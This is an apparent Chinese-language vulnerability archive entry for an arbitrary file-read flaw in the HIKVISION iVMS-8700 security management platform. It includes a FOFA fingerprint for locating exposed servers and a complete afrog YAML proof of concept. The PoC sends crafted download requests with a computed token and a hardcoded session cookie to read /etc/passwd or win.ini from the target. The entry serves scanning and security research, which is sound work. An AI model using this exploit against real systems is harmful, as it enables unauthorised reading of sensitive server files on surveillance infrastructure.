---
title: 'hikvision-ivms-8700-fileread: HIKVISION iVMS-8700综合安防管理平台 download 任意文件下载'
cve: ''
severity: 高危
type: ''
vendor: 海康威视
product: HIKVISION iVMS-8700
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hikvision-ivms-8700-fileread.yaml
biupoc_url: https://poc.biu.life/ti/BzxBl83t8Dyi-thtIM2_PdwAdC4pJ8QjemDR6dT-gWDQtBDREONVMScO7egC0b8bvqktBB89YhT5A2yr5fY8IUZbpmwR7ajec_3i_FYjrmccFpaA5VveOex948KAd250niCBV4uJYKzvTiQg6iHMV0TGTKnjVcLRb9gcaEs8
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/HIKVISION-iVMS-8700%E7%BB%BC%E5%90%88%E5%AE%89%E9%98%B2%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0-download-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/iot/HIKVISION/HIKVISION%20iVMS-8700%E7%BB%BC%E5%90%88%E5%AE%89%E9%98%B2%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20download%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.html
- https://cn-sec.com/archives/1756294.html
- https://stack.chaitin.com/poc/detail/3618
---

# hikvision-ivms-8700-fileread: HIKVISION iVMS-8700综合安防管理平台 download 任意文件下载

> 数据来源：[BiuPoC](https://poc.biu.life/ti/BzxBl83t8Dyi-thtIM2_PdwAdC4pJ8QjemDR6dT-gWDQtBDREONVMScO7egC0b8bvqktBB89YhT5A2yr5fY8IUZbpmwR7ajec_3i_FYjrmccFpaA5VveOex948KAd250niCBV4uJYKzvTiQg6iHMV0TGTKnjVcLRb9gcaEs8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：HIKVISION iVMS-8700
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

HIKVISION iVMS-8700综合安防管理平台存在任意文件读取漏洞，攻击者通过发送特定的请求包可以读取服务器中的敏感文件获取服务器信息fofa: icon_hash="-911494769"

## PoC

```yaml
id: hikvision-ivms-8700-fileread

info:
  name: HIKVISION iVMS-8700综合安防管理平台 download 任意文件下载
  author: peiqi
  severity: high
  verified: false
  description: |-
    HIKVISION iVMS-8700综合安防管理平台存在任意文件读取漏洞，攻击者通过发送特定的请求包可以读取服务器中的敏感文件获取服务器信息
    fofa: icon_hash="-911494769"
  reference:
    - https://mp.weixin.qq.com/s/QA5Wssyrjf3exQbPtK4Hrw
  tags: hikvision,ivms8700,fileread
  created: 2023/06/25

set:
  url: request.url.scheme+"://"+request.url.host+"/eps/api/triggerSnapshot/download"
  token: toUpper(md5(url))
rules:
  r0:
    request:
      method: GET
      path: /eps/api/triggerSnapshot/download?token={{token}}&fileUrl=file:///etc/passwd&fileName=1
      headers:
        Cookie: "ISMS_8700_Sessionname=ABCB193BD9D82CC2D6094F6ED4D81169"
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
  r1:
    request:
      method: GET
      path: /eps/api/triggerSnapshot/download?token={{token}}&fileUrl=file:///C:/windows/win.ini&fileName=1
      headers:
        Cookie: "ISMS_8700_Sessionname=ABCB193BD9D82CC2D6094F6ED4D81169"
    expression: response.status == 200 && response.body.bcontains(b"for 16-bit app support")
expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_hikvision-ivms-8700-fileread-hikvision-ivms-8700综合安防管理平台-download-任意文件下载.yaml`](../../pocs/2025/2025_hikvision-ivms-8700-fileread-hikvision-ivms-8700综合安防管理平台-download-任意文件下载.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hikvision-ivms-8700-fileread.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/HIKVISION-iVMS-8700%E7%BB%BC%E5%90%88%E5%AE%89%E9%98%B2%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0-download-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/iot/HIKVISION/HIKVISION%20iVMS-8700%E7%BB%BC%E5%90%88%E5%AE%89%E9%98%B2%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20download%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.html
- https://cn-sec.com/archives/1756294.html
- https://stack.chaitin.com/poc/detail/3618
